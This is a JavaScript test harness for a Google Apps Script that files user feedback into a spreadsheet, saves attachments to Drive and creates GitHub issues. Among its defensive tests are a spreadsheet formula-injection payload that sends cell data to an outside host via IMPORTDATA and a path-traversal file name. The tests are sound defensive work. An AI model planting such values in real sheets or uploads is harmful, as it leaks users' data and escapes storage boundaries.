// Checks tools/feedback_sheet/Code.gs against an imitation of the Google services it uses.
// Run by tests/test_feedback_sheet_script.py: `node tests/feedback_sheet_harness.js`.
'use strict';

const assert = require('node:assert/strict');
const crypto = require('node:crypto');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');

const CODE = fs.readFileSync(path.join(__dirname, '..', 'tools', 'feedback_sheet', 'Code.gs'), 'utf8');
const PNG = 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==';

/** Google services as far as the script uses them; `world` keeps what they were asked to do. */
function createWorld() {
  const world = { properties: new Map(), folders: [], files: [], fetches: [], alerts: [], logs: [], locks: 0 };
  world.reply = { code: 201, body: { html_url: 'https://github.com/atepart/RnSApp/issues/1' } };
  world.selection = [];
  world.activeSheet = null;

  // A string with = + - @ in front becomes a formula in a real sheet; a leading apostrophe
  // makes it text and is not part of the stored value.
  const store = (value) => {
    if (typeof value !== 'string') return value;
    if (value.startsWith("'")) return value.slice(1);
    if (/^[=+\-@]/.test(value)) throw new Error(`formula written into the sheet: ${value}`);
    return value;
  };

  class Range {
    constructor(sheet, row, column, rows = 1, columns = 1) {
      Object.assign(this, { sheet, row, column, rows, columns });
    }
    getRow() {
      return this.row;
    }
    getLastRow() {
      return this.row + this.rows - 1;
    }
    getValues() {
      const values = [];
      for (let row = this.row; row <= this.getLastRow(); row += 1) {
        const line = [];
        for (let column = this.column; column < this.column + this.columns; column += 1) {
          line.push(this.sheet.get(row, column));
        }
        values.push(line);
      }
      return values;
    }
    setValue(value) {
      this.sheet.set(this.row, this.column, store(value));
      return this;
    }
    setFontWeight() {
      return this;
    }
    createTextFinder(text) {
      const range = this;
      let whole = false;
      return {
        matchEntireCell(flag) {
          whole = flag;
          return this;
        },
        findNext() {
          for (let row = range.row; row <= range.getLastRow(); row += 1) {
            const value = String(range.sheet.get(row, range.column));
            if (whole ? value === text : value.includes(text)) return new Range(range.sheet, row, range.column);
          }
          return null;
        },
      };
    }
  }

  class Sheet {
    constructor(name) {
      this.name = name;
      this.rows = [];
      this.frozen = 0;
    }
    getName() {
      return this.name;
    }
    setName(name) {
      this.name = name;
      return this;
    }
    getLastRow() {
      return this.rows.length;
    }
    appendRow(values) {
      this.rows.push(values.map(store));
      return this;
    }
    getRange(row, column, rows, columns) {
      return new Range(this, row, column, rows, columns);
    }
    setFrozenRows(count) {
      this.frozen = count;
    }
    getActiveRangeList() {
      if (!world.selection.length) return null;
      return { getRanges: () => world.selection.map(([first, last]) => new Range(this, first, 1, last - first + 1, 11)) };
    }
    get(row, column) {
      const value = (this.rows[row - 1] || [])[column - 1];
      return value === undefined ? '' : value;
    }
    set(row, column, value) {
      this.rows[row - 1][column - 1] = value;
    }
  }

  const book = {
    sheets: [new Sheet('Лист1')],
    getId: () => 'book-1',
    getSheetByName: (name) => book.sheets.find((sheet) => sheet.name === name) || null,
    getSheets: () => book.sheets,
    insertSheet: (name) => {
      const sheet = new Sheet(name);
      book.sheets.push(sheet);
      return sheet;
    },
  };
  world.book = book;
  world.sheet = () => book.getSheetByName('Отзывы');

  const ui = {
    alert: (text) => world.alerts.push(text),
    createMenu: (name) => {
      const menu = { name, items: [], addItem: (title, fn) => (menu.items.push([title, fn]), menu), addToUi: () => (world.menu = menu) };
      return menu;
    },
  };

  const makeFolder = (name) => {
    const folder = {
      id: `folder-${world.folders.length + 1}`,
      name,
      trashed: false,
      getId: () => folder.id,
      getName: () => folder.name,
      isTrashed: () => folder.trashed,
      createFile: (blob) => {
        world.files.push({ folder: folder.id, ...blob });
        const url = `https://drive.google.com/file/d/file-${world.files.length}`;
        return { getUrl: () => url };
      },
    };
    world.folders.push(folder);
    return folder;
  };

  world.sandbox = {
    console: { log: (text) => world.logs.push(text) },
    SpreadsheetApp: {
      getActiveSpreadsheet: () => book,
      openById: (id) => {
        assert.equal(id, 'book-1');
        return book;
      },
      getActiveSheet: () => book.getSheetByName(world.activeSheet) || book.sheets[0],
      getUi: () => ui,
    },
    DriveApp: {
      createFolder: makeFolder,
      getFolderById: (id) => {
        const folder = world.folders.find((item) => item.id === id);
        if (!folder) throw new Error('No item with the given ID could be found.');
        return folder;
      },
    },
    PropertiesService: {
      getScriptProperties: () => ({
        getProperty: (key) => (world.properties.has(key) ? world.properties.get(key) : null),
        setProperty(key, value) {
          world.properties.set(key, String(value));
          return this;
        },
      }),
    },
    LockService: { getScriptLock: () => ({ waitLock: () => (world.locks += 1), releaseLock: () => (world.locks -= 1) }) },
    ContentService: {
      MimeType: { JSON: 'application/json' },
      createTextOutput: (text) => ({ text, mimeType: null, setMimeType(type) { this.mimeType = type; return this; } }),
    },
    Utilities: {
      base64Decode: (text) => {
        if (!/^[A-Za-z0-9+/]*={0,2}$/.test(text)) throw new Error('Could not decode string.');
        return [...Buffer.from(text, 'base64')];
      },
      newBlob: (bytes, type, name) => ({ bytes, type, name }),
      formatDate: (date, zone, format) => (format === 'yyyy-MM-dd' ? date.toISOString().slice(0, 10) : date.toISOString()),
      getUuid: () => crypto.randomUUID(),
    },
    UrlFetchApp: {
      fetch: (url, options) => {
        world.fetches.push({ url, options, issue: JSON.parse(options.payload) });
        return { getResponseCode: () => world.reply.code, getContentText: () => JSON.stringify(world.reply.body) };
      },
    },
    Session: { getScriptTimeZone: () => 'Europe/Moscow' },
  };
  vm.createContext(world.sandbox);
  vm.runInContext(CODE, world.sandbox);
  world.run = (code) => vm.runInContext(code, world.sandbox);
  world.post = (body) => {
    const output = world.sandbox.doPost({ postData: { contents: typeof body === 'string' ? body : JSON.stringify(body) } });
    assert.equal(output.mimeType, 'application/json');
    return JSON.parse(output.text);
  };
  return world;
}

function report(overrides = {}) {
  return {
    id: crypto.randomUUID(),
    type: 'bug',
    title: 'Падает расчёт',
    description: 'Нажал «Рассчитать» — ошибка.',
    version: '201',
    system: 'Windows 11',
    log: 'Traceback ...',
    files: [{ name: 'окно.png', type: 'image/png', data: PNG }],
    ...overrides,
  };
}

function ready() {
  const world = createWorld();
  world.sandbox.setup();
  return world;
}

const tests = {
  'setup prepares the sheet and the folder'() {
    const world = createWorld();
    world.sandbox.setup();
    assert.equal(world.book.sheets.length, 1, 'the blank first sheet is reused');
    assert.equal(world.sheet().rows[0][0], 'Дата');
    assert.equal(world.sheet().frozen, 1);
    assert.equal(world.properties.get('SPREADSHEET_ID'), 'book-1');
    assert.equal(world.properties.get('FOLDER_ID'), 'folder-1');
    world.sandbox.setup();
    assert.equal(world.sheet().rows.length, 1, 'a second setup changes nothing');
    assert.equal(world.folders.length, 1);
  },

  'a sheet with other data is left alone'() {
    const world = createWorld();
    world.book.sheets[0].appendRow(['чужие данные']);
    world.sandbox.setup();
    assert.equal(world.book.sheets.length, 2);
    assert.equal(world.book.sheets[0].name, 'Лист1');
  },

  'a report becomes a row with its files on Drive'() {
    const world = ready();
    const sent = report();
    assert.deepEqual(world.post(sent), { ok: true, id: sent.id });
    const row = [...world.sheet().rows[1]]; // arrays and dates of the script come from another realm
    assert.equal(Object.prototype.toString.call(row[0]), '[object Date]');
    assert.deepEqual(row.slice(1), [
      'Ошибка',
      'Падает расчёт',
      'Нажал «Рассчитать» — ошибка.',
      '201',
      'Windows 11',
      'https://drive.google.com/file/d/file-1',
      'Traceback ...',
      sent.id,
      'Новый',
      '',
    ]);
    assert.equal(world.files[0].name, 'окно.png');
    assert.equal(world.files[0].type, 'image/png');
    assert.equal(world.files[0].folder, 'folder-1');
    assert.equal(world.locks, 0, 'the lock is released');
  },

  'a report without files and with only a title is accepted'() {
    const world = ready();
    const sent = { id: 'abcdefgh', type: 'idea', title: 'Тёмная тема для графика' };
    assert.equal(world.post(sent).ok, true);
    assert.deepEqual([...world.sheet().rows[1]].slice(1, 8), ['Предложение', 'Тёмная тема для графика', '', '', '', '', '']);
  },

  'a repeated report is written once'() {
    const world = ready();
    const sent = report();
    world.post(sent);
    assert.deepEqual(world.post(sent), { ok: true, id: sent.id, duplicate: true });
    assert.equal(world.sheet().rows.length, 2);
    assert.equal(world.files.length, 1);
  },

  'text is never run as a formula'() {
    const world = ready();
    const sent = report({ title: '=IMPORTDATA("https://example.com/?"&A2)', description: '-1', log: '@x', version: '+7' });
    assert.equal(world.post(sent).ok, true);
    const row = world.sheet().rows[1];
    assert.equal(row[2], '=IMPORTDATA("https://example.com/?"&A2)');
    assert.equal(row[3], '-1');
    assert.equal(row[7], '@x');
  },

  'long text is cut to the limits'() {
    const world = ready();
    world.post(report({ title: 'т'.repeat(500), log: 'л'.repeat(30000), files: [] }));
    const row = world.sheet().rows[1];
    assert.equal(row[2].length, 200);
    assert.equal(row[7].length, 20000);
  },

  'wrong reports are refused without writing anything'() {
    const world = ready();
    const big = Buffer.alloc(5 * 1024 * 1024 + 1).toString('base64');
    const wrong = [
      ['not json', 'JSON'],
      [{ ...report(), title: '   ' }, 'Нет заголовка'],
      [{ ...report(), type: 'spam' }, 'Неизвестный тип'],
      [{ ...report(), id: 'x' }, 'идентификатора'],
      [{ ...report(), files: Array(6).fill(report().files[0]) }, 'не больше 5'],
      [{ ...report(), files: [{ name: 'a.exe', type: 'application/x-msdownload', data: PNG }] }, 'не принимаются'],
      [{ ...report(), files: [{ name: 'big.png', type: 'image/png', data: big }] }, 'больше 5 МБ'],
      [{ ...report(), files: [{ name: 'empty.png', type: 'image/png', data: '' }] }, 'пустой'],
      [{ ...report(), files: [{ name: 'bad.png', type: 'image/png', data: '%%%' }] }, 'decode'],
      [null, 'Пустой отзыв'],
    ];
    for (const [body, message] of wrong) {
      const answer = world.post(body);
      assert.equal(answer.ok, false, message);
      assert.match(answer.error, new RegExp(message), message);
    }
    const output = world.sandbox.doPost({});
    assert.equal(JSON.parse(output.text).ok, false, 'a request without a body');
    assert.equal(world.sheet().rows.length, 1);
    assert.equal(world.files.length, 0);
  },

  'file names cannot leave the folder'() {
    const world = ready();
    world.post(report({ files: [{ name: '../../секрет/a.png', type: 'image/png', data: PNG }] }));
    assert.equal(world.files[0].name, '.._.._секрет_a.png');
  },

  'the daily limit stops a flood and resets the next day'() {
    const world = ready();
    world.run('LIMITS.perDay = 2');
    assert.equal(world.post(report()).ok, true);
    assert.equal(world.post(report()).ok, true);
    const third = world.post(report());
    assert.equal(third.ok, false);
    assert.match(third.error, /слишком много/);
    assert.equal(world.sheet().rows.length, 3);
    world.properties.set('DAILY_COUNT', JSON.stringify({ day: '2000-01-01', count: 99 }));
    assert.equal(world.post(report()).ok, true);
  },

  'a folder in the trash is replaced'() {
    const world = ready();
    world.folders[0].trashed = true;
    world.post(report());
    assert.equal(world.files[0].folder, 'folder-2');
    assert.equal(world.properties.get('FOLDER_ID'), 'folder-2');
  },

  'issues need a token'() {
    const world = ready();
    world.post(report());
    world.selection = [[2, 2]];
    world.sandbox.createIssues();
    assert.match(world.alerts[0], /GITHUB_TOKEN/);
    assert.equal(world.fetches.length, 0);
  },

  'selected rows become issues once'() {
    const world = ready();
    world.properties.set('GITHUB_TOKEN', 'token-1');
    world.post(report({ description: 'Смотри @octocat, падает.' }));
    world.post(report({ type: 'idea', title: 'Экспорт в CSV', files: [] }));
    world.activeSheet = 'Отзывы';
    world.selection = [[1, 3]]; // the header row is skipped
    world.sandbox.createIssues();
    assert.equal(world.fetches.length, 2);
    const [bug, idea] = world.fetches;
    assert.equal(bug.url, 'https://api.github.com/repos/atepart/RnSApp/issues');
    assert.equal(bug.options.method, 'post');
    assert.equal(bug.options.headers.Authorization, 'Bearer token-1');
    assert.equal(bug.options.muteHttpExceptions, true);
    assert.equal(bug.issue.title, '[Ошибка] Падает расчёт');
    assert.deepEqual(bug.issue.labels, ['bug']);
    assert.match(bug.issue.body, /^Смотри @​octocat, падает\./);
    assert.match(bug.issue.body, /Версия: 201\nСистема: Windows 11\n/);
    assert.match(bug.issue.body, /Файлов: 1, они в таблице отзывов \(строка 2\)\./);
    assert.doesNotMatch(bug.issue.body, /Traceback|drive\.google/, 'the log and the file links stay private');
    assert.equal(idea.issue.title, '[Предложение] Экспорт в CSV');
    assert.deepEqual(idea.issue.labels, ['enhancement']);
    assert.match(idea.issue.body, /Файлов нет\./);
    const sheet = world.sheet();
    assert.equal(sheet.get(2, 11), 'https://github.com/atepart/RnSApp/issues/1');
    assert.equal(sheet.get(2, 10), 'В GitHub');
    assert.match(world.alerts.at(-1), /^Создано issue: 2/);
    world.sandbox.createIssues();
    assert.equal(world.fetches.length, 2, 'rows with an issue are skipped');
    assert.match(world.alerts.at(-1), /строка 2: issue уже есть/);
  },

  'a refused issue is reported and leaves the row as it was'() {
    const world = ready();
    world.properties.set('GITHUB_TOKEN', 'bad');
    world.post(report());
    world.activeSheet = 'Отзывы';
    world.selection = [[2, 2]];
    world.reply = { code: 401, body: { message: 'Bad credentials' } };
    world.sandbox.createIssues();
    assert.match(world.alerts.at(-1), /Создано issue: 0\nстрока 2: GitHub ответил 401: Bad credentials/);
    assert.equal(world.sheet().get(2, 11), '');
    assert.equal(world.sheet().get(2, 10), 'Новый');
  },

  'another repository can be set'() {
    const world = ready();
    world.properties.set('GITHUB_TOKEN', 'token-1');
    world.properties.set('GITHUB_REPO', 'someone/Fork');
    world.post(report());
    world.activeSheet = 'Отзывы';
    world.selection = [[2, 2]];
    world.sandbox.createIssues();
    assert.equal(world.fetches[0].url, 'https://api.github.com/repos/someone/Fork/issues');
  },

  'issues are made only from the reports sheet'() {
    const world = ready();
    world.properties.set('GITHUB_TOKEN', 'token-1');
    world.book.insertSheet('Заметки');
    world.activeSheet = 'Заметки';
    world.selection = [[2, 2]];
    world.sandbox.createIssues();
    assert.match(world.alerts[0], /листе «Отзывы»/);
    world.activeSheet = 'Отзывы';
    world.selection = [];
    world.sandbox.createIssues();
    assert.match(world.alerts[1], /Выделите строки/);
    assert.equal(world.fetches.length, 0);
  },

  'menu, test report and the address check'() {
    const world = ready();
    world.sandbox.onOpen();
    assert.deepEqual(world.menu.items.map(([, fn]) => fn), ['createIssues', 'addTestReport']);
    world.sandbox.addTestReport();
    assert.equal(world.sheet().rows.length, 2);
    assert.equal(world.files.length, 1);
    assert.match(world.alerts[0], /Тестовый отзыв добавлен/);
    assert.match(world.sandbox.doGet().text, /приём отзывов работает/);
  },
};

let failed = 0;
for (const [name, test] of Object.entries(tests)) {
  try {
    test();
    console.log(`ok - ${name}`);
  } catch (error) {
    failed += 1;
    console.log(`FAIL - ${name}\n${error.stack}`);
  }
}
console.log(`${Object.keys(tests).length - failed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
